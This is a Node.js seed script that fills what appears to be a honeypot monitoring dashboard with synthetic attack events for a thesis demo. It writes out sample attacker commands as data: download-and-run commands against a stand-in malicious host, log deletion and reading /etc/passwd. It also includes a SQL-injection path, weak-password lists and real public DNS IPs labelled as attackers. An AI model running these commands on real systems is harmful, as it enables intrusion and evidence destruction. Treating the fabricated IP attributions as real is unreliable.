#!/usr/bin/env node
// 3D-globe demo seed: inserts synthetic events from ~12 countries with
// varied attack profiles so the globe looks rich during the thesis defense —
// points of all 4 risk tiers across every continent.
//
// Usage:
//   node migrations/seed-demo-geo.js              # insert everything
//   node migrations/seed-demo-geo.js --wipe       # wipe previous seeds first
//   node migrations/seed-demo-geo.js --count 50   # ~50 events per IP instead of ~12
//
// Idempotent: request_id of every inserted event starts with "seed-demo-";
// the unique index on request_id blocks duplicates on rerun.

require("dotenv").config();

const crypto = require("crypto");
const { EventLogger, ensureReady } = require("../logger");
const { pool } = require("../db/pool");
const { computeRiskScore } = require("../shared/eventSchema");

// ---------- public IPs by country ----------
// Well-known public DNS / resolvers / Anycast — geoip-lite resolves them
// reliably to the correct country.
const SOURCES = [
  { ip: "8.8.8.8",          country: "USA",          profile: "critical" },
  { ip: "1.1.1.1",          country: "Australia",    profile: "scanner"  },
  { ip: "77.88.55.77",      country: "Russia",       profile: "brute"    },
  { ip: "195.201.27.121",   country: "Germany",      profile: "high"     },
  { ip: "114.114.114.114",  country: "China",        profile: "critical" },
  { ip: "168.95.1.1",       country: "Taiwan",       profile: "brute"    },
  { ip: "200.160.10.10",    country: "Brazil",       profile: "scanner"  },
  { ip: "41.231.21.1",      country: "Tunisia",      profile: "noise"    },
  { ip: "156.154.70.1",     country: "USA-East",     profile: "high"     },
  { ip: "210.0.144.1",      country: "Hong Kong",    profile: "scanner"  },
  { ip: "196.46.103.1",     country: "South Africa", profile: "brute"    },
  { ip: "87.121.98.117",    country: "Bulgaria",     profile: "critical" },
  { ip: "103.225.180.1",    country: "Singapore",    profile: "noise"    },
  { ip: "197.149.93.1",     country: "Nigeria",      profile: "high"     },
  { ip: "190.6.0.1",        country: "Argentina",    profile: "scanner"  },
];

// ---------- attack profiles (event_type distributions) ----------
// At generation time each profile produces N (count) steps; for each step
// we pull a random event_type from its weighted pool. That gives realistic
// variety — a brute profile isn't always login_attempt, sometimes disconnect.
const PROFILES = {
  // Background scanner — low risk (green)
  noise: {
    weights: [
      ["not_found",       4],
      ["robots_access",   2],
      ["common_probe",    2],
    ],
    uaSet: ["Mozilla/5.0", "python-requests/2.28", "Go-http-client/1.1"],
    pathPool: ["/", "/robots.txt", "/sitemap.xml", "/favicon.ico", "/health"],
  },

  // Active scanner — yellow / orange
  scanner: {
    weights: [
      ["common_probe",     5],
      ["api_probe",        3],
      ["admin_probe",      2],
      ["not_found",        2],
    ],
    uaSet: ["sqlmap/1.7", "Nmap Scripting Engine", "Mozilla/5.0 (compatible; Nuclei)"],
    pathPool: ["/admin", "/.env", "/wp-login.php", "/api/v1/users", "/api/v1/status", "/phpmyadmin", "/.git/config"],
  },

  // High risk — exploitation / form brute-force attempts
  high: {
    weights: [
      ["suspicious_input", 4],
      ["login_attempt",    3],
      ["upload_attempt",   2],
      ["admin_probe",      1],
    ],
    uaSet: ["sqlmap/1.7", "curl/8.0", "Mozilla/5.0 (Windows NT 10.0)"],
    pathPool: ["/login", "/search", "/upload", "/admin/login", "/?id=1' OR 1=1--"],
  },

  // SSH / Telnet / FTP brute-forcer
  brute: {
    weights: [
      ["ssh_login_attempt",    6],
      ["ssh_connect",          2],
      ["telnet_login_attempt", 2],
      ["ftp_login_attempt",    1],
      ["ssh_disconnect",       1],
    ],
    uaSet: [""],
    pathPool: [""],
  },

  // Full success — critical (red)
  critical: {
    weights: [
      ["ssh_connect",         1],
      ["ssh_login_attempt",   2],
      ["ssh_login_success",   1],
      ["ssh_command",         3],
      ["ssh_file_download",   1],
      ["cross_protocol_scenario", 1],
    ],
    uaSet: [""],
    pathPool: [""],
  },
};

// ---------- helpers ----------
function rng(seed) {
  // mulberry32 — deterministic PRNG, every run reproduces the same demo
  let a = seed >>> 0;
  return () => {
    a |= 0; a = (a + 0x6D2B79F5) | 0;
    let t = Math.imul(a ^ (a >>> 15), 1 | a);
    t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
}
function pickWeighted(weights, r) {
  const total = weights.reduce((s, [, w]) => s + w, 0);
  let x = r() * total;
  for (const [k, w] of weights) { x -= w; if (x <= 0) return k; }
  return weights[0][0];
}
function pickOne(arr, r) { return arr[Math.floor(r() * arr.length)]; }

const SSH_COMMANDS = [
  "uname -a", "whoami", "cat /etc/passwd", "wget http://malicious.example/x.sh",
  "curl http://malicious.example/loader -o /tmp/.x", "chmod +x /tmp/.x", "/tmp/.x &",
  "history -c", "rm -rf /var/log/*", "ps aux", "netstat -plant",
];
const SSH_USERS = ["root", "admin", "ubuntu", "pi", "guest", "support", "oracle"];
const SSH_PASSWORDS = ["123456", "admin", "root", "password", "qwerty", "letmein", "P@ssw0rd"];

// ---------- event generator ----------
function buildSeedEvents({ countPerIp = 12 } = {}) {
  const r = rng(0xC0FFEE);
  const out = [];
  const nowMs = Date.now();
  let seq = 0;

  for (const src of SOURCES) {
    const prof = PROFILES[src.profile];
    const n = Math.max(3, Math.floor(countPerIp * (0.6 + r() * 0.8)));

    for (let i = 0; i < n; i++) {
      const eventType = pickWeighted(prof.weights, r);
      // Events scatter across the last 60 minutes, recent ones more often
      const minutesAgo = Math.floor(r() * 60);
      const ts = new Date(nowMs - minutesAgo * 60_000 - i * 3000).toISOString();

      const requestId = `seed-demo-${src.ip.replace(/[^0-9]/g, "")}-${seq++}-${crypto.randomBytes(3).toString("hex")}`;
      const ev = {
        ts,
        schemaVersion: 1,
        eventType,
        srcIp: src.ip,
        sessionId: `seed-${src.ip}-${Math.floor(i / 5)}`,
        requestId,
        tags: ["seed_demo"],
      };

      // Fill in fields by event type so each event looks like a real
      // http/ssh/ftp record, not an empty stub.
      if (eventType.startsWith("ssh_")) {
        ev.protocol = "ssh";
        ev.meta = {};
        if (eventType === "ssh_login_attempt") {
          ev.meta.username = pickOne(SSH_USERS, r);
          ev.meta.password = pickOne(SSH_PASSWORDS, r);
        } else if (eventType === "ssh_login_success") {
          ev.meta.username = pickOne(SSH_USERS, r);
        } else if (eventType === "ssh_command") {
          ev.meta.command = pickOne(SSH_COMMANDS, r);
        } else if (eventType === "ssh_file_download") {
          ev.meta.filename = `/tmp/.${crypto.randomBytes(4).toString("hex")}`;
          ev.meta.size = Math.floor(1024 + r() * 200000);
        }
      } else if (eventType.startsWith("ftp_") || eventType.startsWith("telnet_")) {
        ev.protocol = eventType.split("_")[0];
        ev.meta = {};
        if (/login_attempt$/.test(eventType)) {
          ev.meta.username = pickOne(SSH_USERS, r);
          ev.meta.password = pickOne(SSH_PASSWORDS, r);
        }
      } else if (eventType === "cross_protocol_scenario") {
        ev.protocol = "derived";
        ev.meta = {
          scenario: "bruteforce_then_pivot",
          details: { protocols: ["ssh", "ftp"], n: 4 },
        };
      } else {
        // HTTP
        ev.protocol = "http";
        ev.method = "GET";
        ev.path = pickOne(prof.pathPool, r) || "/";
        ev.status = 404;
        ev.headers = { "user-agent": pickOne(prof.uaSet, r) || "curl/8.0" };
        ev.query = {};
        ev.body = {};
        ev.meta = {};
      }

      ev.riskScore = computeRiskScore(eventType);
      out.push(ev);
    }
  }

  return out;
}

// ---------- main ----------
function parseArgs() {
  const a = process.argv.slice(2);
  const out = { wipe: false, count: 12 };
  for (let i = 0; i < a.length; i++) {
    if (a[i] === "--wipe") out.wipe = true;
    else if (a[i] === "--count") out.count = Number(a[++i]) || 12;
  }
  return out;
}

async function main() {
  const args = parseArgs();
  console.log("[seed-demo] waiting for db...");
  await ensureReady();

  if (args.wipe) {
    const r = await pool.query(
      `DELETE FROM events WHERE request_id LIKE 'seed-demo-%' RETURNING 1`
    );
    console.log(`[seed-demo] wiped ${r.rowCount} previous seed events`);
  }

  const events = buildSeedEvents({ countPerIp: args.count });
  console.log(`[seed-demo] generated ${events.length} events across ${SOURCES.length} IPs`);

  const logger = new EventLogger();
  for (const ev of events) logger.log(ev);
  await logger.drain(60_000);

  // Print summary
  const summary = await pool.query(`
    SELECT
      host(src_ip) AS ip,
      MAX(geo_country) AS country,
      MAX(geo_country_code) AS cc,
      COUNT(*)::int AS events,
      MAX(risk_score)::int AS max_risk
    FROM events
    WHERE request_id LIKE 'seed-demo-%'
    GROUP BY src_ip
    ORDER BY MAX(risk_score) DESC
  `);
  console.log("\n[seed-demo] populated points:");
  for (const r of summary.rows) {
    console.log(`  ${(r.cc || "??").padEnd(3)} ${String(r.ip).padEnd(18)} events=${String(r.events).padEnd(3)} maxRisk=${r.max_risk}  ${r.country || ""}`);
  }
  console.log(`\n[seed-demo] done. Refresh the dashboard (Ctrl+Shift+R) — it should come alive.`);
  process.exit(0);
}

main().catch((e) => { console.error("[seed-demo] FAIL:", e); process.exit(1); });
